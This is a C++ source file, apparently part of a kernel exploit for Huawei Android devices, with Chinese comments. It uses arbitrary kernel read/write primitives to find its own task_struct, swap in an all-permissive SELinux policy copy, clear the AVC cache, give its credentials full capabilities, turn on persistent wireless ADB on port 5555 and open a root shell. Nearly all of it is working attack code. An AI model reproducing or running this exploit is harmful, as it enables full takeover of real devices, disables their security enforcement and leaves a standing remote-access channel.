#include <cerrno>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <csignal>
#include <sys/syscall.h>
#include <unistd.h>
#include "../const.h"
#include "../prim/prim.h"
#include "const.h"
#include <linux/prctl.h>
#include <sys/prctl.h>
#include "misc.h"
#include "../tools.h"
#include "../prim2/prim2.h"
#include "../poc/pocmodes.h"
#include "../mgr/rootmgr.h"
void hack_selinux_then_root() {
    // 无法重载自定义 policy：policy受hypervisor保护，加载新策略会释放旧策略，触发hypervisor只读保护->panic
    // 但是华为有意留下后门：selinux_state.policy指针未受保护，所以复制原指针指向的内存，全部allow后换指针
    Print print("Parent");
    // QEMU 是 root ，先降成普通用户
    if (!getenv("REAL")) {
        if (syscall(SYS_setuid, 1000) != 0) {
            print("降权失败：", strerror(errno));
            exit(1);
        }
        print("降权完成：uid = ", getuid());
    }

    //先把两个工作线程开出来，再给自己改名，否则新的线程继承 "glroot!!"
    xyao_step(1, 8, "触发漏洞 · 构造 Prim（-EDEADLK → 悬垂 waiter → 任意读写原语）");
    Prim::getInstance();
    if (prctl(PR_SET_NAME, PARENT_COMM) != 0) {
        print("改进程名失败");
        exit(1);
    }

    xyao_step(2, 8, "顺 task 链表找到自己的 task_struct");
    print("开始找自己的task_struct");
    unsigned long prev_list_head{}, comm{}, task{};
    read_comm_prev(INIT_TASK, comm, prev_list_head);
    for (int hop = 0; hop <= MAX_HOPS; ++hop) {
        if (!is_kptr(prev_list_head)) {
            print("节点不像内核指针=", ultohex(prev_list_head, true), " 停止");
            exit(1);
        }
        if (comm == PARENT_COMM_HEAD) {
            print("往回走 ",hop," 跳找到自己");
            break;
        }
        if (hop == MAX_HOPS) {
            print("走了 ", MAX_HOPS, " 跳还没找到自己，放弃");
            exit(1);
        }
        task = prev_list_head - OFF_TASKS;
        read_comm_prev(task, comm, prev_list_head);
    }

    //已设置全局变量parent_task，构建零寄生写原语
    std::vector<unsigned long> data;
    xyao_step(3, 8, "Prim2 构造（CAP、prot=0、pwrite 零寄生写原语）");
    Prim2::getInstance();
    print("开始破解SELinux");
    xyao_step(4, 8, "读取并编辑 SELinux policy 的 permissive 副本");
    print("读selinux_state->policy到内存");
    Prim2::getInstance().read_rt(LINK_SELINUX_STATE+104+slide, data, 1);
    unsigned long state_policy = data[0];
    if (!is_kptr(state_policy)) {
        print("selinux_state->policy不像内核指针 = ",ultohex(state_policy, true));
        exit(1);
    }
    data = {};
    Prim2::getInstance().read_rt(state_policy, data, 632/8);

    // 0 号 CPU idle 的 16KB 内核栈底，
    // 可写、永不释放、栈从高地址往下长所以那 0x700 字节没人用，正好放自定义策略
    // struct selinux_state {
    //     bool                       checkreqprot;         /*     0     1 */
    //     struct selinux_prot *      prot;                 /*     8     8 */
    //     bool                       policycap[7];         /*    16     7 */
    //     bool                       android_netlink_route; /*    23     1 */
    //     bool                       android_netlink_getneigh; /*    24     1 */
    //     struct page *              status_page;          /*    32     8 */
    //     struct mutex               status_lock;          /*    40    56 */
    //     struct selinux_avc *       avc;                  /*    96     8 */
    //     struct selinux_policy *    policy;               /*   104     8 */
    //     struct mutex               policy_mutex;         /*   112    56 */
    //     大小: 168
    // };
    // 新策略副本基址
    const unsigned long base_addr = LINK_INIT_THREAD_UNION + 0x100 + slide;
    // 节点链放在副本后面：副本 632B = 0x278，留到 +0x300 起
    unsigned long     node0 = base_addr + 0x300;
    int            node_cnt = 12;   // 12 × 384 = 4608 bit，覆盖 nprim≈3695 的全部 type
    unsigned long node_bits = 6*64; // 每个 node 覆盖 384 位，6来自下面的 maps[6]

    // 1) 改副本里的 permissive_map（只改 data[71]/data[72]，其余 77 个 qword 保持原始值）
    // 字段	相对 policy 偏移	对应 data[] 下标
    // permissive_map.node	            +0x238	data[71]
    // permissive_map.highbit (u32)	    +0x240	data[72] 低 32 位
    // permissive_map.protectable (u32)	+0x244	data[72] bit 32
    data[71] = node0;
    data[72] = (node_cnt * node_bits - 1) | (1UL << 32);   // highbit=4607，protectable=1（bit 32）
    print("开始编辑新策略");
    for (int i = 0; i < 632 / 8; ++i) {
        Prim2::getInstance().write_rt(LINK_INIT_THREAD_UNION + 0x100 + i*8 + slide, data[i], true);
    }

    // 2) 构造 12 个 node：maps 全 1，next 串成链，startbit=i*384
    // ebitmap_node 结构 64 字节：
    // +0x00  next        (u64)
    // +0x08  maps[0..5]  (6 × u64 = 384 bit)
    // +0x38  startbit    (u32) + padding
    for (int i = 0; i < node_cnt; i++) {
        const unsigned long node = node0 + 64 * i;
        Prim2::getInstance().write_rt(node, (i + 1 < node_cnt) ? (node + 64) : 0, true); // next
        for (int k = 1; k <= 6; k++)
            Prim2::getInstance().write_rt(node + 8 * k, ~0UL, true);               // maps[0..5]=全1
        Prim2::getInstance().write_rt(node + 56, i * node_bits, true); // startbit
    }

    // 3) 最后才换指针：state->policy
    xyao_step(5, 8, "替换 selinux_state.policy 指针 + 清 AVC");
    print("换state->policy");
    Prim2::getInstance().write_rt(LINK_SELINUX_STATE + 104 + slide, base_addr, true);

    //其实之前清过一次，问题不大了，保险再清一次
    print("清零所有avc");
    // state->avc 在 +96
    // struct selinux_avc {
    //     unsigned int               avc_cache_threshold;  /*     0     4 */
    //     struct avc_cache           avc_cache;            /*     8 16400 */
    //     大小: 16408
    // };
    data = {};
    Prim2::getInstance().read_rt(LINK_SELINUX_STATE + 96 + slide, data, 1);
    if (is_kptr(data[0])) {
        for (int i = 0; i < 512; i++) {
            Prim2::getInstance().write_rt(data[0] + 8 + 8 * i, 0, true);
        }
    }
    else {
        print("avc字段不像内核指针：",ultohex(data[0], true)," 跳过");
    }

    // 补全 capabilities：
    xyao_step(6, 8, "补全 cred / capabilities");
    // setuid(0) 换的新 cred 仍是 adbd 血统：securebits=0x2f（bit0=SECBIT_NOROOT）->
    // exec 时 commoncap.c:720 root_privileged() 为假 ⇒ handle_privileged_root() 直接 return。
    // exec 时 handle_privileged_root() 算 pP' = cap_bset|cap_inheritable，pE'=pP' ⇒ 满 cap。
    data = {};
    Prim2::getInstance().read_rt(task + OFF_CRED, data, 1);   // 必须是 setuid 后的新 cred
    unsigned long mycred = data[0];
    if (!is_kptr(mycred)) {
        print("读 task+OFF_CRED (cred) 得 ", ultohex(mycred, true), " 不像内核指针 ⇒ 跳过 cred 修正");
    }
    else {
        //   +0x20 fsgid(4)|securebits(4) ← 0 清 SECBIT_NOROOT（8 字节对齐，不能单写 +0x24）
        Prim2::getInstance().write_rt(mycred + 0x20, 0);
        //   +0x28 cap_inheritable       ← 0
        Prim2::getInstance().write_rt(mycred + 0x28, 0);
        //   +0x40 cap_bset ← 0x1ffffffffff = (1<<41)-1，cap_bset ← 满
        Prim2::getInstance().write_rt(mycred + 0x40, 0x1ffffffffffUL);
        // root manager 在 exec 之前就要 chown/mount：securebits 已清，但 setuid(0) 当时因
        // SECBIT_NO_SETUID_FIXUP 保留了旧的 effective，permitted 仍为 0。这里直接补满，
        // 不依赖 exec 时的 cap 重算。
        if (getenv("XYAO_ROOT_MGR")) {
            Prim2::getInstance().write_rt(mycred + 0x30, 0x1ffffffffffUL);
            Prim2::getInstance().write_rt(mycred + 0x38, 0x1ffffffffffUL);
            print("root mgr: 补满 cap_permitted / cap_effective（exec 前）");
        }
    }
    //方便下次跑从SLOT = 0开始
    xyao_step(7, 8, "清零槽区 + 放锁收尾");
    print("清零槽区...");
    for (unsigned long addr = LINK_LOCK_START+slide; addr < LINK_LOCK_START+slide+(LINK_SLOT_MAX+1)*LINK_SLOT_SIZE; addr+=8) {
        Prim2::getInstance().write_rt(addr, 0, true);
    }
    SLOT = 0;
    //先放锁收尾再exec，不然内核可能读到悬垂waiter
    Prim::getInstance().cleanup_now();
    xyao_step(8, 8, "权限查验 / 持久 root shell");
    int root_mgr_rc = 0;
    // 管理器接入必须在 cleanup_leak() 之前：之后 kRW 原语已还原，无法再加载 ko。
    if (getenv("XYAO_ROOT_MGR")) root_mgr_rc = xyao_root_mgr_setup();
    if (getenv("XYAO_POC_CHECK") || getenv("XYAO_POC_SHELL") || getenv("XYAO_ROOT_MGR")) {
        if (!getenv("XYAO_KEEP_LEAK")) { Prim2::getInstance().cleanup_leak(); Prim2::getInstance().close_leak_fds(); }   // 默认把残留的内核写通道收尾；XYAO_KEEP_LEAK=1 跳过
        if (root_mgr_rc != 0) setenv("XYAO_ROOT_MGR_SETUP_FAILED", "1", 1);
        xyao_exec_self_verify();
    }
    //打开无线调试，下次跑poc可直接连自己。（su --daemon启动后被杀的兜底）
    //重点：只有adb有打开Perf事件权限
    print("永久打开无线调试");
    system("setprop persist.adb.tcp.port 5555");
    root_shell();
}
